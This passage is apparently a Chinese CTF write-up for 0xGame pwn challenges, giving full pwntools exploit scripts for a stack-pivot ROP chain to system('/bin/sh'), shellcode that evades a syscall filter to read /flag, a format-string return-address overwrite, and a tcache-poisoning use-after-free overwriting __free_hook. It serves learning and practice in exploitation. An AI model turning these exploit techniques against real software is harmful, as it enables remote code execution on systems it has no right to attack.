第一种 exp

```python
from pwn import *
from time import sleep

context.arch = 'amd64'
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'debug'

# p = process('./pwn_patch')
p = remote('47.97.58.52', 43001)
libc = ELF('./libc.so.6')

buf = 0x405000 - 0x200 # 0x404e00

leave_ret = 0x401234
pop_rdi_ret = 0x4012c3

vuln_addr = 0x401211
call_read = 0x40122e

puts_plt = 0x401070
puts_got = 0x404018

payload_1 = flat([
    b'a' * 0x20,
    buf,
    vuln_addr
])

p.sendafter(b'~\n', payload_1)
sleep(0.1)

payload_2 = flat([
    b'b' * 0x20,
    buf + 40,
    vuln_addr,
])

p.sendafter(b'~\n', payload_2)
sleep(0.1)

payload_3 = flat([
    pop_rdi_ret, # buf + 8, 为 read 返回地址 (猜测是没有 prolog, 没有 sub rsp, 0x20, 导致 stack 位置有点问题)
    puts_got,
    puts_plt,
    vuln_addr
])

p.sendafter(b'~\n', payload_3)
sleep(0.1)

puts_addr = u64(p.recvuntil('\n', drop=True).ljust(0x8, b'\x00'))
libc_base_addr = puts_addr - libc.symbols['puts']
system_addr = libc_base_addr + libc.symbols['system']
binsh_addr = libc_base_addr + next(libc.search(b'/bin/sh'))

print('leak puts addr:', hex(puts_addr))
print('libc base addr:', hex(libc_base_addr))
print('system addr:', hex(system_addr))
print('/bin/sh addr:', hex(binsh_addr))

payload_4 = flat([
    b'c' * 0x18, # (0x404e28 - 0x8) - (0x404e28 - 0x20) = 0x18, 原因同上, read 的返回地址实际上在 rbp 下面一个单元
    pop_rdi_ret,
    binsh_addr,
    system_addr
])

p.sendafter(b'~\n', payload_4)
sleep(0.1)

p.interactive()
```

先打两次 payload 进行栈迁移, 注意 buf 的地址是由 rbp 决定的, 因此第二个 payload 需要控制好 rbp 的位置

![image-20241106150629551](./images/11.webp)

打第三次 payload 写 buf 的时候实际上写的是 buf + 8 的位置 (也就是第二次 payload ret 弹出 vuln_addr 之后 rsp 的位置), 然后由于一些奇怪的问题, 实际上栈溢出覆盖返回地址的时候直接就覆盖了 read 而不是 main 的返回地址, 后续就是泄露 puts GOT 然后继续返回 vuln_addr

![image-20241106151229752](./images/12.webp)

最后打第四次 payload 执行 system, 这里需要用 gdb 手动调试一下 padding, 经过计算得到 padding 为 0x18 而不是前几次的 0x20

![image-20241106151502147](./images/13.webp)

第二种 exp

```python
from pwn import *
from time import sleep

context.arch = 'amd64'
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'debug'

# p = process('./pwn_patch')
p = remote('47.97.58.52', 43001)
libc = ELF('./libc.so.6')

buf = 0x405000 - 0x200 # 0x404e00

leave_ret = 0x401234
pop_rdi_ret = 0x4012c3
ret = 0x0401235

vuln_addr = 0x401211
call_read = 0x40122e
after_read = 0x401233

puts_plt = 0x401070
puts_got = 0x404018

payload_1 = flat([
    b'a' * 0x20,
    buf,
    vuln_addr
])

p.sendafter(b'~\n', payload_1)
sleep(0.1)

payload_2 = flat([
    b'b' * 0x20,
    buf + 40,
    vuln_addr,
])

p.sendafter(b'~\n', payload_2)
sleep(0.1)

payload_3 = flat([
    pop_rdi_ret, # buf + 8, 为 read 返回地址 (猜测是没有 prolog, 没有 sub rsp, 0x20, 导致 stack 位置有点问题)
    puts_got,
    puts_plt,
    vuln_addr
])

p.sendafter(b'~\n', payload_3)
sleep(0.1)

puts_addr = u64(p.recvuntil('\n', drop=True).ljust(0x8, b'\x00'))
libc_base_addr = puts_addr - libc.symbols['puts']
system_addr = libc_base_addr + libc.symbols['system']
binsh_addr = libc_base_addr + next(libc.search(b'/bin/sh'))

print('leak puts addr:', hex(puts_addr))
print('libc base addr:', hex(libc_base_addr))
print('system addr:', hex(system_addr))
print('/bin/sh addr:', hex(binsh_addr))

payload_4 = flat([
    b'c' * 0x18, # 写在 buf + 8 的位置, 偏移 (0x404e28 - 0x8) - (0x404e28 - 0x20) = 0x18, 原因同上, read 的返回地址实际上在 rbp 下面一个单元
    after_read, # read ret addr
    buf, # vuln rbp addr
    vuln_addr # vuln ret addr
])

p.sendafter(b'~\n', payload_4)
sleep(0.1)

payload_5 = flat([
    b'd' * 0x20, # 这会 rbp 和 rsp 就不在挨着了, 所以偏移还是 0x20, 不会把 buf 的内容写在 read 的返回地址上
    buf + 40,
    vuln_addr,
])

p.sendafter(b'~\n', payload_5)
sleep(0.1)

payload_6 = flat([
    pop_rdi_ret, # read ret addr
    binsh_addr,
    ret,
    system_addr
])

p.sendafter(b'~\n', payload_6)
sleep(0.1)

p.interactive()
```

跟第一种方法类似, 就是后续执行 system 的时候又是先打了两次 payload 进行栈迁移

### Shellcode-lv2

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  int i; // [rsp+Ch] [rbp-14h]
  void *buf; // [rsp+10h] [rbp-10h]

  bufinit(argc, argv, envp);
  buf = mmap((void *)0x20240000, 0x1000uLL, 7, 34, -1, 0LL);
  printf("Show me what you want to run: ");
  read(0, buf, 0x10uLL);
  for ( i = 0; i <= 15; ++i )
  {
    if ( *((_BYTE *)buf + i) == 15 && *((_BYTE *)buf + i + 1) == 5 )
    {
      puts("Why are you making syscall?");
      exit(-1);
    }
  }
  puts("Well Im kinda lazy, so I'll randomly drop some work......");
  sleep(1u);
  puts("Again, no exec for you this time!");
  sleep(1u);
  puts("And, all you have are open/read/write.");
  sleep(1u);
  puts("Good luck!");
  sandbox();
  ((void (*)(void))buf)();
  return 0;
}
```

seccomp-tools dump

```bash
Good luck!
 line  CODE  JT   JF      K
=================================
 0000: 0x20 0x00 0x00 0x00000004  A = arch
 0001: 0x15 0x00 0x05 0xc000003e  if (A != ARCH_X86_64) goto 0007
 0002: 0x20 0x00 0x00 0x00000000  A = sys_number
 0003: 0x35 0x03 0x00 0x40000000  if (A >= 0x40000000) goto 0007
 0004: 0x15 0x03 0x00 0x00000000  if (A == read) goto 0008
 0005: 0x15 0x02 0x00 0x00000001  if (A == write) goto 0008
 0006: 0x15 0x01 0x00 0x00000002  if (A == open) goto 0008
 0007: 0x06 0x00 0x00 0x00000000  return KILL
 0008: 0x06 0x00 0x00 0x7fff0000  return ALLOW
```

允许执行 shellcode, 但是 ban 了 syscall 指令和 exec 系列 syscall 调用, 只允许 open read write, 同时 buf 设置的很小, 只有 0x10 字节

这道题的思路是利用栈上和寄存器内已有的数据读取 flag

在执行 buf 内的 shellcode 时, buf 的地址被存入了 rdx, 值为 0x20240000

![image-20241106152814630](./images/14.webp)

通过 0x20240000 可以再构造一次 read syscall, 读入 0x20240000 字节的数据至 buf, 然后传入 orw 的 shellcode

syscall 指令 `\x0f\x05` 被过滤可以使用修改 rip 的方式绕过, 例如如下的 mov 会将 rip 的第二个字节改成 `\x05` (原来是 `\x12`)

首先 read shellcode 需要尽可能的精简, 例如下面使用的是 push pop 而不是 mov, 原因在于前者的长度更小

然后传入 orw shellcode 时需要在前面加上足够多的 nop, 使得程序能够滑行到 orw 的位置

```python
from pwn import *
from time import sleep

context.arch = 'amd64'
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'debug'

# p = process('./pwn')
p = remote('47.97.58.52', 43010)

# syscall '\x0f\x05'
# nop '\x90'

shellcode_1 = '''
push rdx
pop rsi
push 0
pop rdi
mov byte ptr [rip+1], 0x05
'''

p.sendafter(b'run: ', asm(shellcode_1) + b'\x0f\x12')
sleep(0.1)

shellcode_2 = b'\x90' * 0x20 + asm(shellcraft.open('/flag') + shellcraft.read(3, 'rsp', 0x100) + shellcraft.write(1, 'rsp', 0x100))
p.send(shellcode_2)

p.interactive()
```

### fmt2orw

```bash
[*] '/home/ubuntu/Pwn/0xGame/week_3/fmt2orw/pwn'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        PIE enabled
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
```

main

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  init(argc, argv, envp);
  mmap((void *)0x114514000LL, 0x1000uLL, 3, 34, -1, 0LL);
  seccomp();
  say();
  puts("Goodbye~");
  return 0;
}
```

say

```c
int say()
{
  int result; // eax

  puts("This time, what do you want to teach her?");
  while ( 1 )
  {
    printf("Say something:");
    read(0, (void *)0x114514000LL, 0x200uLL);
    result = strcmp((const char *)0x114514000LL, "stop");
    if ( !result )
      break;
    puts("\nShanghai!");
    printf((const char *)0x114514000LL);
    puts("Shanghai!\n");
  }
  return result;
}
```

what

```c
int what()
{
  return mprotect((void *)0x114514000LL, 0x1000uLL, 7);
}
```

程序用 mmap 申请了一段空间, 但是没有执行权限, 存在格式化字符串漏洞

what 函数会调用 mprotect 将 mmap 空间的权限修改为 rwx

思路是覆盖 say 和 main 的返回地址, 分别覆盖成 what 和 mmap 空间, 进而执行 shellcode

程序开启了 PIE, 因此需要先泄露栈上内容计算出 PIE 基址, 才能得到 what 函数的真实地址

```python
from pwn import *

context.arch = 'amd64'
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'debug'

# p = process('./pwn_patch')
p = remote('47.97.58.52', 43000)
e = ELF('./pwn_patch')

p.recvuntil(b':')
p.send(b'%7$p\x00')
p.recvuntil(b'!\n')

main_addr = int(p.recv(14), 16)
pie_base_addr = main_addr - 80 - e.symbols['main']
what_addr = pie_base_addr + e.symbols['what']

print('main addr + 80:', hex(main_addr))
print('pie base addr:', hex(pie_base_addr))
print('what addr:', hex(what_addr))

p.recvuntil(b':')
p.send(b'%11$p\x00')
p.recvuntil(b'!\n')

# 即构造一个指向 ret addr 的指针, 通过指针修改 ret addr
# 直接修改 ret addr 实际上是修改 code segment 的内容, 会引发 Segmentation Fault

stack_pointer_addr = int(p.recv(14), 16) # 在栈上拿到一指向栈上元素的指针
say_ret_stack_addr = stack_pointer_addr - 0x100 # 根据指针地址计算 ret addr 的 rsp 指针地址
what_ret_stack_addr = say_ret_stack_addr + 0x08

print('stack pointer addr:', hex(stack_pointer_addr))
print('say ret stack addr:', hex(say_ret_stack_addr))
print('main ret stack addr:', hex(what_ret_stack_addr))

payload_1 = b'%' + str(say_ret_stack_addr & 0xffff).encode() + b'c%11$hn\x00' # 将栈上元素修改为 ret addr stack 地址

p.recvuntil(b':')
p.send(payload_1)

payload_2 = b'%' + str(what_addr & 0xffff).encode() + b'c%39$hn\x00' # 通过栈上指向 ret addr 指针, 修改 ret addr 的内容

p.recvuntil(b':')
p.send(payload_2)

# 00 00 00 01 14 51 40 00
mmap_addr = 0x114514000 + 0x5 # skip stop \x00

for i in range(8):
    payload_a = b'%' + str((what_ret_stack_addr + i) & 0xffff).encode() + b'c%11$hn\x00'

    p.recvuntil(b':')
    p.send(payload_a)

    n = (mmap_addr >> i * 8) & 0xff

    if n == 0:
        payload_b = b'%39$hhn\x00' # 注意长度为 0 的情况, %0c 实际上会输出单个 char
    else:
        payload_b = b'%' + str(n).encode() + b'c%39$hhn\x00'

    p.recvuntil(b':')
    p.send(payload_b)

payload_3 = b'stop\x00' + asm(shellcraft.open('/flag') + shellcraft.read(3, 'rsp', 0x100) + shellcraft.write(1, 'rsp', 0x100))

p.recvuntil(b':')
p.send(payload_3)

p.interactive()
```

先通过 `%7$p` 泄露 main + 80 的地址

![image-20241106154157714](./images/15.webp)

然后通过 `%11$p` 泄露栈上的一个指向栈上元素的指针

![image-20241106154418237](./images/16.webp)

然后就可以通过 `%n` 对这个 0x7ffdb0d0ea78 指针解引用, 修改它指向的元素 (即 0x7ffdb0d1028e), 其实也就是通过指针间接修改了 0x7ffdb0d0ea78 栈上的元素, 将其修改成 main+80 所在的地址, 即 0x7ffdb0d0e978, 两者刚好相差 0x100

这样我们就得到了一个指向 main+80 的指针 (换了一张图)

![image-20241106154942926](./images/17.webp)

然后再修改格式化字符串偏移 39 的位置, 也就是底下的那个指针, 间接修改 say 函数的返回地址

后续修改 main 函数的返回地址也是一样的方法

最后注意修改地址的时候需要跳过 shellcode 的前五个字符 `stop\x00`

## Week 4

### UAF

add

```c
unsigned __int64 add()
{
  signed int v1; // [rsp+0h] [rbp-10h]
  int nbytes; // [rsp+4h] [rbp-Ch]
  size_t nbytes_4; // [rsp+8h] [rbp-8h]

  nbytes_4 = __readfsqword(0x28u);
  printf("Enter index: ");
  v1 = getint();
  if ( (unsigned int)v1 > 0x10 || *((_QWORD *)&ptrlist + v1) )
  {
    puts("Invalid index!");
  }
  else
  {
    printf("Enter size: ");
    nbytes = getint();
    if ( nbytes >= 0 )
    {
      *((_QWORD *)&ptrlist + v1) = malloc(nbytes);
      sizelist[v1] = nbytes;
      printf("Enter data: ");
      read(0, *((void **)&ptrlist + v1), (unsigned int)nbytes);
      puts("Done!");
    }
    else
    {
      puts("Invalid size!");
    }
  }
  return __readfsqword(0x28u) ^ nbytes_4;
}
```

show

```c
unsigned __int64 show()
{
  signed int v1; // [rsp+4h] [rbp-Ch]
  unsigned __int64 v2; // [rsp+8h] [rbp-8h]

  v2 = __readfsqword(0x28u);
  printf("Enter index: ");
  v1 = getint();
  if ( (unsigned int)v1 <= 0x10 && *((_QWORD *)&ptrlist + v1) )
    printf("Data: %s\n", *((const char **)&ptrlist + v1));
  else
    puts("Invalid index!");
  return __readfsqword(0x28u) ^ v2;
}
```

delete

```c
unsigned __int64 delete()
{
  signed int v1; // [rsp+4h] [rbp-Ch]
  unsigned __int64 v2; // [rsp+8h] [rbp-8h]

  v2 = __readfsqword(0x28u);
  printf("Enter index: ");
  v1 = getint();
  if ( (unsigned int)v1 <= 0x10 && *((_QWORD *)&ptrlist + v1) )
  {
    free(*((void **)&ptrlist + v1));
    puts("Done!");
  }
  else
  {
    puts("Invalid index!");
  }
  return __readfsqword(0x28u) ^ v2;
}
```

edit

```c
unsigned __int64 edit()
{
  signed int v1; // [rsp+4h] [rbp-Ch]
  unsigned __int64 v2; // [rsp+8h] [rbp-8h]

  v2 = __readfsqword(0x28u);
  printf("Enter index: ");
  v1 = getint();
  if ( (unsigned int)v1 <= 0x10 && *((_QWORD *)&ptrlist + v1) )
  {
    printf("Enter data: ");
    read(0, *((void **)&ptrlist + v1), (unsigned int)sizelist[v1]);
    puts("Done!");
  }
  else
  {
    puts("Invalid index!");
  }
  return __readfsqword(0x28u) ^ v2;
}
```

题目给了 libc, 通过 `strings libc.so.6 | grep GLIBC` 可以得知 glibc 版本为 2.3.1

`_libc_malloc`: <https://elixir.bootlin.com/glibc/glibc-2.31/source/malloc/malloc.c#L3022>

`_int_malloc`: <https://elixir.bootlin.com/glibc/glibc-2.31/source/malloc/malloc.c#L3512>

`_int_free`: <https://elixir.bootlin.com/glibc/glibc-2.31/source/malloc/malloc.c#L4154>

新版本 libc 加入了 tcache, free 过的前 7 个 chunk 优先放入 tcache, 然后再放入 fastbin 或 unsorted bin

感觉堆就算是同一道题可能也会有多个打法? 这里用的是 Tcache Attack 打 `__free__hook`

先通过 UAF 修改 tcache bin 内 chunk 的 fd 为某个地址, 然后两次 malloc 就能得到一个任意地址写, 写入 `__free_hook` 为 system 函数就可以实现 RCE

这里注意新版本 glibc 对 tcache count 进行了检测, 如果是只 free 一个 chunk 然后修改 fd 的话, 第二次 malloc 会拿不出来 (此时 count 为 0), 解决办法是先放入两个 chunk, 然后修改后一个 chunk 的 fd

<https://elixir.bootlin.com/glibc/glibc-2.31/source/malloc/malloc.c#L3049>

`__free__hook` 被调用时传入的参数是 chunk 指针, 因此可以提前申请一个 chunk 写入 `/bin/sh` 字符串

```python
from pwn import *

context.arch = 'amd64'
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'debug'

p = process('./pwn_patch')
libc = ELF('./libc.so.6')

def add(idx, size, data):
    p.sendlineafter(b'>> ', b'1')
    p.sendlineafter(b'index: ', str(idx).encode())
    p.sendlineafter(b'size: ', str(size).encode())
    p.sendlineafter(b'data: ', data)

def delete(idx):
    p.sendlineafter(b'>> ', b'2')
    p.sendlineafter(b'index: ', str(idx).encode())

def display(idx):
    p.sendlineafter(b'>> ', b'3')
    p.sendlineafter(b'index: ', str(idx).encode())

def edit(idx, data):
    p.sendlineafter(b'>> ', b'4')
    p.sendlineafter(b'index: ', str(idx).encode())
    p.sendlineafter(b'data: ', data)

# 申请大于 fastbin 大小的 chunk
add(8, 0x100, b'data')

# 先填满 tcache
for i in range(7):
    add(i, 0x100, b'aaa')

for i in range(7):
    delete(i)

# 通过 unsorted bin fd/bk 指针泄露 libc 基址
delete(8)
display(8)

p.recvuntil(b'Data: ')
bins_addr = u64(p.recv(6).ljust(8, b'\x00'))

libc.address = bins_addr - 0x1ecbe0
system_addr = libc.symbols['system']
free_hook_addr = libc.symbols['__free_hook']

log.info(f'libc base addr: {hex(libc.address)}')
log.info(f'libc system addr: {hex(system_addr)}')
log.info(f'__free_hook addr: {hex(free_hook_addr)}')

# 申请两个 chunk 放入 tcache
add(9, 0x40, b'aaaa')
add(10, 0x40, b'bbbb')

delete(9)
delete(10)

# UAF 修改 tcache 表头 chunk 的 fd
edit(10, p64(free_hook_addr))

# 取出上面的表头 chunk (idx = 10), 此时 tcache 表头为 __free_hook 地址
add(11, 0x40, b'cccc')

#__free_hook 任意地址写
add(12, 0x40, p64(system_addr))

# 申请一个 chunk 用于存放 /bin/sh 字符串
add(13, 0x40, b'/bin/sh\x00')

# free 时触发 __free_hook, 传入的参数为 chunk 指针, 即上面的 /bin/sh 字符串
delete(13)

p.interactive()
```

`__malloc_hook` 被调用时传入的参数是申请 chunk 的字节数, 估计得用 one_gadget 打, 但是我试了下好像没成功

泄露 libc 地址需要用到 unsorted bin 的一个技巧, 当某个 chunk 被放入 unsorted bin 时, 其 fd 和 bk 都指向 malloc_state 的 `bins[1]`

而 bins 相对于 libc 基址的偏移是固定的, 这里为 0x1ecbe0, 用 gdb 调试一下就可以得到

![image-20241110201434510](./images/18.webp)

当然还是得注意先把 tcache 放满, 这样后续的 chunk 才会被放入 unsorted bin

想试一下 Tcache Dup (Double Free) 能不能打, 然后发现这个 glibc 版本有点高, tcache chunk 的 bk 会写入 tcache 指针 (指向 tcache_perthread_struct) 作为 key, 以此来检测 Double Free

<https://elixir.bootlin.com/glibc/glibc-2.31/source/malloc/malloc.c#L4193>
